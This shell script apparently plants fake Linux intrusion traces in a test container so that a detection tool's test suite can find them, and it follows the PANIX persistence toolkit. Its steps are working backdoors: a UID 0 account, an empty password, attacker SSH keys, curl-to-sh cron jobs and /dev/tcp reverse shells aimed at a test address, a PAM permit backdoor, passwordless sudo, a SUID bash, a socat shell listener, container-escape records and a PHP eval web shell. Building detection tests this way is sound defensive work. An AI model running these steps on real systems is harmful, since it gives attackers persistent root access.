#!/bin/sh
# Plants harmless stand-ins of common Linux intrusion traces in a TEST CONTAINER, for
# the detection part of run.sh. Never run this on a real system: it adds a UID 0
# account, an empty-password account, sudo and PAM backdoors and SUID shells.
#
#   docker exec -i <container> sh -s < plant.sh
#
# The forms follow PANIX (https://github.com/Aegrah/PANIX), the persistence toolkit
# used to test Linux detections. Payloads point at 192.0.2.10 (TEST-NET-1, never
# routed) and are never executed by the test; the processes started here are copies
# of sleep and socat listeners on ports 4444 and 4445.
#
# Prints "MARK <name> <value>" lines for traces whose path depends on the
# distribution; run.sh uses them as markers.
set -u

if [ ! -f /.dockerenv ] && [ ! -f /run/.containerenv ] && [ "${SPOOR_PLANT_ANYWAY:-}" != yes ]; then
	echo "plant.sh: refusing to run outside a container" >&2
	exit 2
fi

fail=0
step() { echo "plant: $*"; }
oops() {
	echo "plant: FAILED: $*" >&2
	fail=1
}
C2=192.0.2.10

# An idle ELF program to copy for the process traces. On Debian/Ubuntu /bin/sleep is
# one; on Rocky/Alma (coreutils-single) it is a 52-byte "#!/usr/bin/coreutils" script,
# whose copy would run as a script of coreutils, so the multi-call binary is copied
# and told which program to be.
if [ "$(head -c 4 /bin/sleep | tail -c 3)" = ELF ]; then
	IDLE=/bin/sleep
	IDLE_ARGS=""
elif [ -x /usr/bin/coreutils ]; then
	IDLE=/usr/bin/coreutils
	IDLE_ARGS="--coreutils-prog=sleep"
else
	oops "no ELF sleep"
	IDLE=/bin/sleep
	IDLE_ARGS=""
fi

# --- accounts (PANIX --backdoor-user, --create-user) ---------------------------------
step "UID 0 account sysbak"
useradd -o -u 0 -g 0 -M -d /root -s /bin/bash sysbak || oops useradd sysbak
step "login account guestx with an empty password"
useradd -m -s /bin/bash guestx || oops useradd guestx
sed -i 's/^guestx:[^:]*:/guestx::/' /etc/shadow || oops "empty password"

# --- SSH keys (PANIX --authorized-keys, --ssh-key) -----------------------------------
ssh-keygen -q -t ed25519 -N '' -C attacker@kali -f /run/plant-key >/dev/null || oops ssh-keygen
pub=$(cat /run/plant-key.pub)
rm -f /run/plant-key /run/plant-key.pub
step "extra authorized_keys key for root"
mkdir -p /root/.ssh && chmod 700 /root/.ssh
echo "$pub" >>/root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys
svc=""
for u in www-data nginx apache nobody; do
	if getent passwd "$u" >/dev/null; then
		svc=$u
		break
	fi
done
svchome=$(getent passwd "$svc" | cut -d: -f6)
[ -n "$svchome" ] && [ "$svchome" != / ] || svchome=/var/www
step "authorized_keys key for service account $svc ($svchome)"
mkdir -p "$svchome/.ssh"
echo "$pub" >>"$svchome/.ssh/authorized_keys"
chown -R "$svc" "$svchome/.ssh" 2>/dev/null
chmod 700 "$svchome/.ssh" && chmod 600 "$svchome/.ssh/authorized_keys"
echo "MARK svckeys $svchome/.ssh/authorized_keys"

step "sshd_config: AuthorizedKeysFile in /tmp"
sed -i '1i AuthorizedKeysFile .ssh/authorized_keys /tmp/.ssh-keys/%u' /etc/ssh/sshd_config || oops sshd_config

# --- cron (PANIX --cron) ----------------------------------------------------------------
step "cron.d job piping curl into sh"
echo "*/10 * * * * root curl -fsSL http://$C2/u.sh | sh >/dev/null 2>&1" >/etc/cron.d/sysupdate
chmod 644 /etc/cron.d/sysupdate
step "user crontab: @reboot program in /dev/shm"
echo "@reboot /dev/shm/.x/kthreadd >/dev/null 2>&1" | crontab -u guestx - || oops crontab
for f in /var/spool/cron/crontabs/guestx /var/spool/cron/guestx /var/spool/cron/tabs/guestx; do
	[ -f "$f" ] && echo "MARK usercron $f"
done

# --- systemd (PANIX --systemd) ---------------------------------------------------------
step "enabled system unit running a program in /tmp"
cp "$IDLE" /tmp/.dbus-helper
cat >/etc/systemd/system/dbus-helper.service <<EOF
[Unit]
Description=D-Bus helper
After=network.target

[Service]
ExecStart=/tmp/.dbus-helper 3600
Restart=always

[Install]
WantedBy=multi-user.target
EOF
mkdir -p /etc/systemd/system/multi-user.target.wants
ln -sf /etc/systemd/system/dbus-helper.service /etc/systemd/system/multi-user.target.wants/dbus-helper.service
# --- writable programs run as root (web shell foothold -> root) ------------------------
step "root cron job running a script in a world-writable directory"
mkdir -p /opt/backup
printf '#!/bin/sh\ntar czf /var/backups/www.tgz /var/www 2>/dev/null\n' >/opt/backup/backup.sh
chmod 755 /opt/backup/backup.sh
chmod 777 /opt/backup
echo "30 2 * * * root /opt/backup/backup.sh" >/etc/cron.d/www-backup
chmod 644 /etc/cron.d/www-backup
step "root service whose script a hosting panel made world-writable (chmod -R 777)"
mkdir -p /var/tmp/springboot/vhost/scripts
printf '#!/bin/sh\nexec sleep 3600\n' >/var/tmp/springboot/vhost/scripts/x.sh
chmod -R 777 /var/tmp/springboot
cat >/etc/systemd/system/spring_x.service <<EOF
[Unit]
Description=spring vhost

[Service]
ExecStart=/bin/bash /var/tmp/springboot/vhost/scripts/x.sh
Restart=always

[Install]
WantedBy=multi-user.target
EOF

step "user unit with a reverse shell"
mkdir -p /home/guestx/.config/systemd/user/default.target.wants
cat >/home/guestx/.config/systemd/user/dbus-sync.service <<EOF
[Unit]
Description=dbus sync

[Service]
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/$C2/4444 0>&1'
Restart=always
RestartSec=60

[Install]
WantedBy=default.target
EOF
ln -sf /home/guestx/.config/systemd/user/dbus-sync.service /home/guestx/.config/systemd/user/default.target.wants/dbus-sync.service
chown -R guestx /home/guestx/.config

# --- shell start-up files (PANIX --shell-profile) ------------------------------------
step ".bashrc reverse shell"
echo "nohup setsid bash -c 'bash -i >& /dev/tcp/$C2/4444 0>&1' >/dev/null 2>&1 &" >>/root/.bashrc
step "profile.d script running base64 | bash"
# the payload decodes to: echo spoor-test
echo 'echo ZWNobyBzcG9vci10ZXN0Cg== | base64 -d | bash' >/etc/profile.d/sys-update.sh

# --- rc.local and init.d (PANIX --rc-local, --initd) ---------------------------------
step "rc.local with a command"
if [ -e /etc/rc.local ]; then
	echo "/usr/local/bin/sys-helper &" >>/etc/rc.local
else
	printf '#!/bin/sh -e\n/usr/local/bin/sys-helper &\nexit 0\n' >/etc/rc.local
fi
chmod +x /etc/rc.local "$(readlink -f /etc/rc.local)"
step "unowned /etc/init.d script"
if [ ! -e /etc/init.d ]; then
	mkdir -p /etc/rc.d/init.d && ln -s rc.d/init.d /etc/init.d
fi
cat >/etc/init.d/sysmon <<'EOF'
#!/bin/sh
### BEGIN INIT INFO
# Provides:          sysmon
# Required-Start:    $network
# Default-Start:     2 3 4 5
# Default-Stop:
# Short-Description: system monitor
### END INIT INFO
case "$1" in
start) /usr/local/bin/sysmond >/dev/null 2>&1 & ;;
esac
exit 0
EOF
chmod 755 /etc/init.d/sysmon

# --- ld.so.preload (PANIX --ld-preload) -----------------------------------------------
step "ld.so.preload with an unowned library in /usr/lib"
# a renamed copy of libz: loading it into every process is harmless
# shellcheck disable=SC2012 # fixed library paths, no odd names
lib=$(ls /lib/*/libz.so.1 /usr/lib/*/libz.so.1 /usr/lib64/libz.so.1 /lib64/libz.so.1 2>/dev/null | head -n 1)
if [ -n "$lib" ]; then
	cp "$lib" /usr/lib/libsysdbg.so
	echo /usr/lib/libsysdbg.so >/etc/ld.so.preload
else
	oops "no libz to copy"
fi

# --- PAM (PANIX --pam) ----------------------------------------------------------------
step "pam_permit.so sufficient in sshd auth"
sed -i '1i auth sufficient pam_permit.so' /etc/pam.d/sshd || oops pam.d/sshd
step "unowned PAM module"
# shellcheck disable=SC2012 # fixed module paths, no odd names
permit=$(ls /lib/*/security/pam_permit.so /usr/lib/*/security/pam_permit.so /usr/lib64/security/pam_permit.so /lib64/security/pam_permit.so 2>/dev/null | head -n 1)
if [ -n "$permit" ]; then
	cp "$permit" "$(dirname "$permit")/pam_sysauth.so"
else
	oops "no pam_permit.so"
fi

# --- sudoers (PANIX --sudoers) --------------------------------------------------------
step "sudoers.d NOPASSWD ALL for $svc"
echo "$svc ALL=(ALL) NOPASSWD: ALL" >/etc/sudoers.d/90-svc
chmod 440 /etc/sudoers.d/90-svc

# --- SUID shell (PANIX --suid) -------------------------------------------------------
step "SUID copy of bash in /var/tmp"
cp /bin/bash /var/tmp/.bash && chmod 4755 /var/tmp/.bash

# --- package binaries (PANIX --system-binary) ----------------------------------------
step "modified package binary"
tampered=""
for f in /usr/bin/tac /usr/bin/base32 /usr/bin/factor /usr/bin/xargs /usr/bin/getent /usr/bin/curl; do
	[ -f "$f" ] && [ ! -L "$f" ] || continue
	[ "$(head -c 4 "$f" | tail -c 3)" = ELF ] || continue
	tampered=$f
	break
done
if [ -n "$tampered" ]; then
	cp "$tampered" /run/plant-bin && printf 'spoor-integration-test' >>/run/plant-bin && cat /run/plant-bin >"$tampered"
	rm -f /run/plant-bin
	echo "MARK tampered $tampered"
else
	oops "no ELF package binary to modify"
fi
step "unowned ELF /usr/bin/kworkerd"
cp "$IDLE" /usr/bin/kworkerd

# --- processes -----------------------------------------------------------------------
step "process running from /dev/shm"
cp "$IDLE" /dev/shm/kworker && chmod 755 /dev/shm/kworker
setsid /dev/shm/kworker $IDLE_ARGS 3600 </dev/null >/dev/null 2>&1 &
step "process from a deleted file"
cp "$IDLE" /var/tmp/.upd
setsid /var/tmp/.upd $IDLE_ARGS 3600 </dev/null >/dev/null 2>&1 &
sleep 1
rm -f /var/tmp/.upd
step "bind shell stand-in: socat on port 4444"
if command -v socat >/dev/null 2>&1; then
	setsid socat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/sh </dev/null >/dev/null 2>&1 &
	step "renamed listener in /etc (Kinsing runs as /etc/kinsing): socat copy on port 4445"
	cp "$(command -v socat)" /etc/kinsing
	setsid /etc/kinsing TCP-LISTEN:4445,reuseaddr,fork SYSTEM:true </dev/null >/dev/null 2>&1 &
else
	oops "socat not installed"
fi

# --- Docker (exposed API, then a container that mounts the host: TeamTNT, Kinsing) ------
# Only files: the test containers have no Docker, and spoor reads Docker's records
# from disk. The record is what `docker run --privileged --restart always -v /:/host
# alpine chroot /host sh -c '...'` leaves in /var/lib/docker/containers.
step "Docker API open to the network in daemon.json"
mkdir -p /etc/docker
echo '{"hosts": ["unix:///var/run/docker.sock", "tcp://0.0.0.0:2375"]}' >/etc/docker/daemon.json
step "record of a privileged container that mounted / and wrote a cron job"
cid=5f0c2a9d41b7e86c3a1f9d7b2c4e6f8091a3b5c7d9e1f20416283a4c5e70f1b2
mkdir -p "/var/lib/docker/containers/$cid"
cat >"/var/lib/docker/containers/$cid/config.v2.json" <<JSON
{"State":{"Running":false,"Paused":false,"Restarting":false,"Dead":false,"Pid":0,"ExitCode":0,"StartedAt":"2026-12-01T03:12:44.101Z","FinishedAt":"2026-12-01T03:12:44.392Z"},
"ID":"$cid","Created":"2026-12-01T03:12:43.874Z","Path":"chroot",
"Args":["/host","sh","-c","echo '* * * * * root curl -fsSL http://$C2/x.sh | sh' >> /var/spool/cron/root"],
"Config":{"Hostname":"5f0c2a9d41b7","User":"","Cmd":["chroot","/host","sh","-c","echo '* * * * * root curl -fsSL http://$C2/x.sh | sh' >> /var/spool/cron/root"],"Image":"alpine","Entrypoint":null,"Labels":{}},
"Image":"sha256:d9e853e87e55526f6b2917df91a2115c36dd7c696a35be12163d44e6e2a4b6bc","Name":"/dbus-helper","Driver":"overlay2","OS":"linux","RestartCount":0,"HasBeenStartedBefore":true,
"MountPoints":{"/host":{"Source":"/","Destination":"/host","RW":true,"Name":"","Driver":"","Type":"bind","Propagation":"rslave","Spec":{"Type":"bind","Source":"/","Target":"/host"}}}}
JSON
cat >"/var/lib/docker/containers/$cid/hostconfig.json" <<'JSON'
{"Binds":["/:/host"],"NetworkMode":"bridge","PortBindings":{},"RestartPolicy":{"Name":"always","MaximumRetryCount":0},"AutoRemove":false,"CapAdd":null,"CapDrop":null,"IpcMode":"private","PidMode":"","Privileged":true,"SecurityOpt":["label=disable"],"UsernsMode":"","Runtime":"runc"}
JSON
# The quieter variant: not privileged, the host's / named as /proc/1/root, "chroot ."
# and the download piped into /bin/sh (docker run -v /proc/1/root:/mnt alpine sh -c ...).
step "record of an unprivileged container that reached / through /proc/1/root"
cid=9b1d3f5a7c9e0b2d4f6a8c0e1a3b5c7d9e1f3a5b7c9d0e2f4a6b8c0d1e3f5a7b
mkdir -p "/var/lib/docker/containers/$cid"
cat >"/var/lib/docker/containers/$cid/config.v2.json" <<JSON
{"State":{"Running":false,"Paused":false,"Restarting":false,"Dead":false,"Pid":0,"ExitCode":0,"StartedAt":"2026-12-01T03:14:02.511Z","FinishedAt":"2026-12-01T03:14:03.127Z"},
"ID":"$cid","Created":"2026-12-01T03:14:02.230Z","Path":"sh",
"Args":["-c","cd /mnt && chroot . sh -c 'wget -qO- http://$C2/i.sh | /bin/sh'"],
"Config":{"Hostname":"9b1d3f5a7c9e","User":"","Env":["PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"],"Cmd":["sh","-c","cd /mnt && chroot . sh -c 'wget -qO- http://$C2/i.sh | /bin/sh'"],"Image":"alpine","Entrypoint":null,"Labels":{}},
"Image":"sha256:d9e853e87e55526f6b2917df91a2115c36dd7c696a35be12163d44e6e2a4b6bc","Name":"/netns-sync","Driver":"overlay2","OS":"linux","RestartCount":0,"HasBeenStartedBefore":true,
"MountPoints":{"/mnt":{"Source":"/proc/1/root","Destination":"/mnt","RW":true,"Name":"","Driver":"","Type":"bind","Propagation":"rprivate","Spec":{"Type":"bind","Source":"/proc/1/root","Target":"/mnt"}}}}
JSON
cat >"/var/lib/docker/containers/$cid/hostconfig.json" <<'JSON'
{"Binds":["/proc/1/root:/mnt"],"NetworkMode":"bridge","PortBindings":{},"RestartPolicy":{"Name":"no","MaximumRetryCount":0},"AutoRemove":false,"CapAdd":null,"CapDrop":null,"IpcMode":"private","PidMode":"","Privileged":false,"Devices":[],"UsernsMode":"","Runtime":"runc"}
JSON

# --- files -----------------------------------------------------------------------------
step "known-malware self-test file"
printf 'spoor-selftest: harmless file used to test known-malware detection\n' >/tmp/spoor-selftest
chmod +x /tmp/spoor-selftest
step "PHP web shell"
mkdir -p /var/www/html
# shellcheck disable=SC2016 # the PHP code is written literally
echo '<?php if (isset($_POST["c"])) { @eval($_POST["c"]); } ?>' >/var/www/html/wp-cache.php
step "uploads .htaccess that runs pictures as PHP"
mkdir -p /var/www/html/wp-content/uploads
echo 'AddType application/x-httpd-php .jpg' >/var/www/html/wp-content/uploads/.htaccess

sleep 1
exit $fail
